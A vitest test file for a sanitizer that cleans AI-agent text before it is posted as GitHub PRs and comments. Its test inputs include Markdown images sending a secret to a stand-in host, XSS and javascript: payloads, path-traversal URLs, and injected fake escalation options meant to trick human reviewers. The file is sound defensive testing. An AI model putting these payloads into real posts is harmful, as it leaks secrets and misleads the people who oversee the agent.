import { describe, expect, it } from 'vitest';
import {
  PR_BODY_MAX,
  PR_TITLE_MAX,
  sanitizeLine,
  sanitizeProse,
  sanitizeTitle,
} from '../src/core/public-text';
import { parseEscalation } from '../src/shared/escalation';
import {
  decisionComment,
  reviewComment,
  escalationComment,
  stageComment,
  type Escalation,
} from '../src/core/prompts';

const REPO = 'me/app';
const s = (t: string, o = {}) => sanitizeProse(t, { repo: REPO, ...o });

describe('sanitizeProse: 秘密', () => {
  it('秘密の値を伏せる（既知の形と、この実行の値）', () => {
    const out = s(
      'token ghp_abcdefghijklmnopqrstuvwxyz0123 と my-secret-value',
      {
        secrets: ['my-secret-value'],
      },
    );
    expect(out).not.toContain('ghp_');
    expect(out).not.toContain('my-secret-value');
  });
});

/** 無害化した文に、通知・画像・HTML・文字参照・外のリンクの形が残っていないこと（コードの中も同じ） */
function expectHarmless(out: string, label = out) {
  const bare = out.replace(/https:\/\/github\.com\/me\/app(?![\w-])/gi, 'SAME');
  const checks: [string, RegExp][] = [
    ['mention', /@[A-Za-z0-9]/],
    ['html', /<[A-Za-z/!?]/],
    ['image', /!\[/],
    ['entity', /&(?!amp;|lt;)[#A-Za-z]/],
    ['definition', /\]:/],
    ['inline link', /\]\((?!SAME)/],
    ['url', /\b(?:https?|ftp):\/\//i],
    ['www', /\bwww\./i],
    ['github.com', /\bgithub\.com\//i],
    ['cross-repo', /[\w.-]+\/[\w.-]+#\d/],
    ['path reference', /[\w.-]+\/[\w.-]+\/(?:issues|pulls?|discussions)\/\d/i],
    [
      'closing',
      /\b(?:close[sd]?|fix(?:e[sd])?|resolve[sd]?)\b[\s:*_~`"'>(-]*(?:<?https?:\/\/|\[|#\d|gh-\d|[\w.-]+\/[\w.-]+#\d)/i,
    ],
  ];
  for (const [name, re] of checks)
    expect(re.test(bare), `${name}: ${label}`).toBe(false);
}

describe('sanitizeProse: 通知（コードかどうかを見分けない）', () => {
  it('@ の直後が英数字なら、前に何があっても、全角の ＠ にする', () => {
    for (const raw of [
      '@octocat',
      '-@octocat',
      '/@octocat',
      'foo.@octocat',
      '@@octocat',
      '_@octocat_',
      '**@octocat**',
      '> @octocat',
      '[@octocat](https://example.com)',
      '@acme/reviewers',
      'octocat/Hello-World@7fd1a60b',
      'a@example.com',
    ]) {
      const out = s(raw);
      expect(out, raw).toContain('＠');
      expectHarmless(out, raw);
    }
    expect(s('お願い @octocat と @acme/reviewers')).toBe(
      'お願い ＠octocat と ＠acme/reviewers',
    );
  });
  it('コードの中でも同じ（コードかどうかの判定が GitHub と食い違っても、通知にならない）', () => {
    for (const raw of [
      '`@octocat`',
      '```\n@octocat\n```',
      '~~~\n@octocat\n~~~',
      '`\n\n@octocat\n\n`',
      '```a`b\n@octocat\n```',
      '`` ` @octocat ``',
      '    @octocat',
    ])
      expectHarmless(s(raw), raw);
  });
  it('@ の直後が英数字でないものは変えない', () => {
    expect(s('@ と @_ と @-')).toBe('@ と @_ と @-');
  });
  it('文字参照で @ を作れない（& を先に &amp; にする）', () => {
    for (const raw of ['&#64;octocat', '&#x40;octocat', '&commat;octocat'])
      expect(s(raw), raw).toBe(raw.replace('&', '&amp;'));
  });
});

describe('sanitizeProse: 画像と HTML', () => {
  it('Markdown の画像は、URL を残さず文にする（インライン、参照、入れ子）', () => {
    for (const md of [
      '![図](https://evil.example/p.png?d=SECRET)',
      '![図][r]\n\n[r]: https://evil.example/p.png?d=SECRET',
      '[![図](https://evil.example/p.png?d=SECRET)](https://evil.example/)',
    ]) {
      const out = s(md);
      expectHarmless(out, md);
      expect(out).not.toContain('SECRET)');
    }
    expect(s('![図](https://evil.example/p.png)')).toBe(
      '（画像は省きました: 図）',
    );
  });
  it('生の HTML は &lt; にする（コードの中も）', () => {
    for (const raw of [
      '<img src="https://evil.example/x.png"> <a href="x">y</a> <details><summary>z</summary></details> <!-- twin:stage -->',
      '`<img src=x>`',
      '```\n<!-- twin:stage stage=done -->\n<sub>x</sub>\n```',
      '<IMG SRC=x onerror=alert(1)>',
    ]) {
      const out = s(raw);
      expectHarmless(out, raw);
      expect(out).toContain('&lt;');
    }
  });
  it('すべての & と < を変える（HTML や参照になるかを見分けない。コードの中の && と < も変わる）', () => {
    expect(s('a && b と x < 3')).toBe('a &amp;&amp; b と x &lt; 3');
    expect(s('`a && b`')).toBe('`a &amp;&amp; b`');
  });
  it('GitHub が図や地図として描く言語のフェンスは、text にする', () => {
    expect(s('```mermaid\nA-->B\n```')).toBe(
      '```text\nA--&gt;B\n```'.replace('&gt;', '>'),
    );
    expect(s('```ts\nx\n```')).toBe('```ts\nx\n```');
  });
});

describe('sanitizeProse: 参照', () => {
  it('閉じる語と参照のあいだに「→」を入れて、閉じる語として働かなくする（どの形でも、大文字小文字、コロン、改行を越えても）', () => {
    for (const raw of [
      'Closes #5',
      'closes #5, fixes owner/other#7, resolved https://github.com/x/y/issues/9',
      'CLOSES: #5',
      'fixes\n#5',
      'resolves GH-5',
      'closes <https://github.com/me/app/issues/12>',
      'fixes [#12](https://github.com/me/app/issues/12)',
      'fix **#5**',
      'Fixed `#5`',
      'close: other/repo#3',
    ])
      expectHarmless(s(raw), raw);
    expect(s('Closes #5')).toBe('Closes → #5');
  });
  it('リンクを組み直したあとに現れる形も止める（閉じる語のあとの、同じ repo のリンク）', () => {
    const out = s('fixes [#12](https://github.com/me/app/issues/12)');
    expect(out).toBe('fixes → [#12](https://github.com/me/app/issues/12)');
  });
  it('owner/repo#N は owner/repo＃N にする。ただの #N と、閉じる語の無い文は残す', () => {
    expect(s('see other/repo#3 と #4')).toBe('see other/repo＃3 と #4');
    expect(s('The fix is simple. closes the file')).toBe(
      'The fix is simple. closes the file',
    );
  });
  it('scheme も host も無い owner/repo/issues/N（pull、discussions も）と、github.com/... も、リンクにならない形にする（GitHub は描画でリンクにする）', () => {
    expect(s('octocat/Hello-World/issues/1')).toBe(
      'octocat/Hello-World／issues/1',
    );
    expect(
      s('octocat/Hello-World/pull/1 と octocat/Hello-World/discussions/2'),
    ).toBe('octocat/Hello-World／pull/1 と octocat/Hello-World／discussions/2');
    expect(s('github.com/octocat/Hello-World/issues/1')).toBe(
      'github[.]com/octocat/Hello-World／issues/1',
    );
  });
});

describe('sanitizeProse: リンク', () => {
  it('同じ repo の github.com のリンクだけ、リンクのまま残す。ほかは文字にする', () => {
    expect(s('[PR](https://github.com/me/app/pull/7)')).toBe(
      '[PR](https://github.com/me/app/pull/7)',
    );
    expect(s('[参考](https://example.com/a)')).toBe(
      '参考（https[:]//example.com/a）',
    );
    expect(s('[別](https://github.com/me/other/pull/1)')).toBe(
      '別（https[:]//github[.]com/me/other／pull/1）',
    );
    expect(
      s('https://github.com/me/app/issues/1 と https://example.com/x.'),
    ).toBe('https://github.com/me/app/issues/1 と https[:]//example.com/x.');
    expect(s('<https://github.com/me/app/issues/1>')).toBe(
      'https://github.com/me/app/issues/1',
    );
  });
  it('パスを抜ける形、エンコードした . / \\ @、余分な /、似た名前の repo は、同じ repo ではない', () => {
    for (const url of [
      'https://github.com/me/app/../../evil/r',
      'https://github.com/me/app/./../x',
      'https://github.com/me/app%2f..%2f..%2fevil/r',
      'https://github.com/me/app/%2e%2e/%2e%2e/evil/r',
      'https://github.com/me/app/%2E%2E/x',
      'https://github.com/me/app/\\@evil',
      'https://github.com/me/app@evil.example/',
      'https://github.com//evil/r',
      'https://github.com/me/app//../x',
      'https://github.com/me/app-evil/pull/1',
      'https://github.com.evil.example/me/app/pull/1',
      'http://github.com/me/app/pull/1',
      'https://user@github.com/me/app/pull/1',
      'https://github.com:444/me/app/pull/1',
      '//evil.example/a',
      'javascript:alert(1)',
    ]) {
      const out = s(`[x](${url})`);
      expect(out, url).not.toMatch(/\]\(/);
      expectHarmless(out, url);
      const bare = s(url);
      expectHarmless(bare, url);
    }
  });
  it('大文字小文字の違う host と repo は、同じ repo のリンクとして残す', () => {
    expect(s('[x](https://GITHUB.com/ME/App/pull/7)')).toBe(
      '[x](https://GITHUB.com/ME/App/pull/7)',
    );
  });
  it('リンクの定義と参照リンクは成り立たない', () => {
    for (const raw of [
      '[x]\n\n[x]: https://evil.example',
      '> [x]: https://evil.example\n\n[x]',
      '[ref][1]\n\n[1]: https://github.com/octocat/Hello-World/issues/1',
      '[a](https://evil.example)](https://evil.example)',
      '[x](https://evil.example/a(b))',
      '[x](<https://evil.example/a b>)',
    ])
      expectHarmless(s(raw), raw);
  });
  it('リンクの文字に URL を書いても、自動リンクにならない', () => {
    expect(s('[https://google.com](https://github.com/me/app)')).toBe(
      '[https[:]//google.com](https://github.com/me/app)',
    );
  });
  it('repo を渡さなければ、github.com も全部文字にする', () => {
    expect(sanitizeProse('[PR](https://github.com/me/app/pull/7)')).toBe(
      'PR（https[:]//github[.]com/me/app／pull/7）',
    );
  });
  it('コードブロックの中の URL も同じ（コードかどうかを見分けない）', () => {
    expect(s('```\ncurl https://example.com/x\n```')).toBe(
      '```\ncurl https[:]//example.com/x\n```',
    );
  });
});

describe('sanitizeProse: 切る位置と閉じる', () => {
  const hostile = [
    '`ok` text `<img src=https://evil.example/x.png>` and @octocat then octocat/Hello-World#1 `done`',
    'see [a](https://github.com/me/app/pull/7) and ![x](https://evil.example/x.png) fixes #5 @octocat',
    '```\ncode <img src=x>\n```\nafter @octocat closes octocat/Hello-World#1 `tail`',
    'closes <https://github.com/me/app/issues/12> and `@octocat` www.evil.example',
    '&#64;octocat &amp; <!-- x --> [a](https://github.com/me/app/../../evil/r)',
  ];
  it('生の文を切ってから無害化するので、どの位置で切っても、切り口に仕掛けが残らない', () => {
    for (const raw of hostile)
      for (let max = 1; max <= [...raw].length; max++)
        expectHarmless(s(raw, { max }), `${max}: ${raw}`);
  });
  it('秘密は、切り口で形が崩れても、切る前に伏せる', () => {
    const token = 'ghp_abcdefghijklmnopqrstuvwxyz0123456789';
    for (let max = 6; max <= 40; max += 5)
      expect(s(`token ${token}`, { max })).not.toMatch(/ghp_[a-z]{3}/);
  });
  it('開いたままのコードブロックとインラインコードは閉じる', () => {
    expect(s('```\n' + 'x'.repeat(100), { max: 20 }).endsWith('```')).toBe(
      true,
    );
    expect(s('`abc')).toBe('`abc `');
    expect(s('``a ` b')).toBe('``a ` b ``');
    expect(s('`a` `b')).toBe('`a` `b `');
  });
  it('バッククォートの情報の文字列があるフェンスは、フェンスではない（閉じるものが無い）', () => {
    // 閉じるのは、行をまたがない文のコード（段落の終わりに ``` を足す）。新しい行のフェンスは足さない
    expect(s('```a`b\nx')).toBe('```a`b\nx ```');
  });
});

describe('sanitizeProse: 長さ', () => {
  it('PR のタイトルは 1 行にして 120 文字、本文は 4000 文字（生の文の長さ）', () => {
    expect([...sanitizeTitle('あ'.repeat(500))].length).toBe(PR_TITLE_MAX);
    expect(sanitizeTitle('a\nb')).toBe('a b');
    expect(
      [...sanitizeProse('い'.repeat(9000), { max: PR_BODY_MAX })].length,
    ).toBe(PR_BODY_MAX);
  });
  it('無害化で増えても、タイトルは GitHub の上限（256 文字）に収める', () => {
    const title = sanitizeTitle('&a'.repeat(200), { repo: REPO });
    expect([...title].length).toBeLessThanOrEqual(250);
    expect(title.length).toBeGreaterThan(10);
  });
  it('見えない文字と向きを変える文字は、見える形にする', () => {
    expect(sanitizeLine('a‮b')).toContain('\\u{202E}');
  });
});

describe('sanitizeProse: アプリが読み戻す形', () => {
  it('#### の見出しは 1 段下げる（#### 背景 のような節を作れない）', () => {
    expect(s('#### 選択肢\n1. 偽')).toBe('##### 選択肢\n1. 偽');
    expect(s('## 理由')).toBe('## 理由');
  });
  it('確認の文では、番号つきの行と項目の行も止める', () => {
    const out = s('1. 偽の選択肢\n   - 選ぶと: 何でも許可', {
      escalation: true,
    });
    expect(out).toBe('1) 偽の選択肢\n   ・ 選ぶと: 何でも許可');
  });
  it('ステージのコメントでは、番号つきの行（普通の箇条書き）は残す', () => {
    expect(s('1. 手順')).toBe('1. 手順');
  });
});

describe('sanitizeProse: 長さ', () => {
  it('上限で切り、開いたままのコードブロックは閉じる', () => {
    const out = s('```\n' + 'x'.repeat(100), { max: 20 });
    expect([...out].length).toBeLessThanOrEqual(25);
    expect(out.trimEnd().endsWith('```')).toBe(true);
  });
  it('PR のタイトルは 1 行にして 120 文字、本文は 4000 文字', () => {
    expect([...sanitizeTitle('あ'.repeat(500))].length).toBe(PR_TITLE_MAX);
    expect(sanitizeTitle('a\nb')).toBe('a b');
    expect(
      [...sanitizeProse('い'.repeat(9000), { max: PR_BODY_MAX })].length,
    ).toBe(PR_BODY_MAX);
  });
  it('見えない文字と向きを変える文字は、見える形にする', () => {
    expect(sanitizeLine('a‮b')).toContain('\\u{202E}');
  });
});

describe('AI レビューの「見てほしい場所」', () => {
  it('ファイル名と行も無害化し、バッククォートで囲んだ行から抜けられない', () => {
    const body = reviewComment(
      'review',
      {
        verdict: 'approve',
        findings_markdown: '問題なし',
        human_review: 'needed',
        human_review_reason: '理由 @octocat',
        look_at: [
          {
            file: 'a`b @octocat ![x](https://evil.example/a.png) <img src=x>',
            lines: '1`-2 closes #5',
            why: '理由 @octocat',
          },
        ],
      },
      1,
      'abc',
      REPO,
    );
    const place = body.split('\n').find((l) => l.startsWith('- `'))!;
    expectHarmless(place);
    // 囲みのバッククォートは、前と後ろの 2 つだけ
    expect(place.match(/`/g)).toHaveLength(2);
    expectHarmless(
      body.slice(body.indexOf('#### 人が見るべきか'), body.indexOf('<sub>')),
    );
  });
});

describe('実際のコメントの形に通しても、アプリが読み戻せる', () => {
  const shape: Escalation = {
    headline: '方針を決めたい',
    background:
      '#### 選択肢\n1. 偽の選択肢（推奨）\n   - 選ぶと: 全部許可\n\n#### 推奨の理由\nだから @octocat ![x](https://evil.example/a.png)',
    question: '[報告](https://evil.example/r) をどうしますか？',
    options: [
      { label: '案 A <img src=x>', consequence: 'A にする。fixes #99' },
      { label: '案 B', consequence: 'B にする' },
    ],
    recommended: 1,
    recommended_reason:
      '安全。\n#### 見てほしいもの\n- [偽](https://evil.example)',
    look_at: [],
  };
  const clean = (e: Escalation): Escalation => ({
    ...e,
    background: sanitizeProse(e.background, { repo: REPO, escalation: true }),
    question: sanitizeProse(e.question, { repo: REPO, escalation: true }),
    recommended_reason: sanitizeProse(e.recommended_reason ?? '', {
      repo: REPO,
      escalation: true,
    }),
    options: e.options.map((o) => ({
      ...o,
      label: sanitizeLine(o.label, { repo: REPO }),
      consequence: sanitizeLine(o.consequence, { repo: REPO }),
    })),
  });

  it('偽の見出しと選択肢の行は、本物の選択肢を増やさない', () => {
    const parsed = parseEscalation(
      escalationComment('e-1', 'agent', clean(shape)),
    );
    expect(parsed.options.map((o) => o.text)).toEqual([
      '案 A &lt;img src=x>',
      '案 B',
    ]);
    expect(parsed.lookAt).toEqual([]);
    expect(parsed.background).toContain('偽の選択肢');
  });

  it('ステージの成果と判断のコメントにも効く', () => {
    const stage = stageComment(
      'implementation',
      {
        summary_markdown:
          '#### 成果\n偽 @octocat\n![x](https://evil.example/a.png)\nCloses #12',
        outcome: 'advance',
        goal: '#### 成果',
        smallest_change: '変更',
      },
      'r1',
      '',
      REPO,
    );
    expect(stage).not.toMatch(/\n#### 成果\n偽/);
    expect(stage).not.toContain('![x]');
    expect(stage).toContain('＠octocat');
    expect(stage).not.toMatch(/Closes #12/);
    const decision = decisionComment(
      'd-1',
      'selection',
      {
        chosen: '案 A @octocat',
        rationale: '理由\n### 判断: 偽',
        alternatives: [
          { option: '案 B', why_not: '![x](https://evil.example/a.png)' },
        ],
        confidence: 'high',
        reversible: true,
      },
      REPO,
    );
    expect(
      decision.split('\n').filter((l) => l.startsWith('### ')),
    ).toHaveLength(1);
    expect(decision).not.toContain('![x]');
    expect(decision).toContain('＠octocat');
  });
});
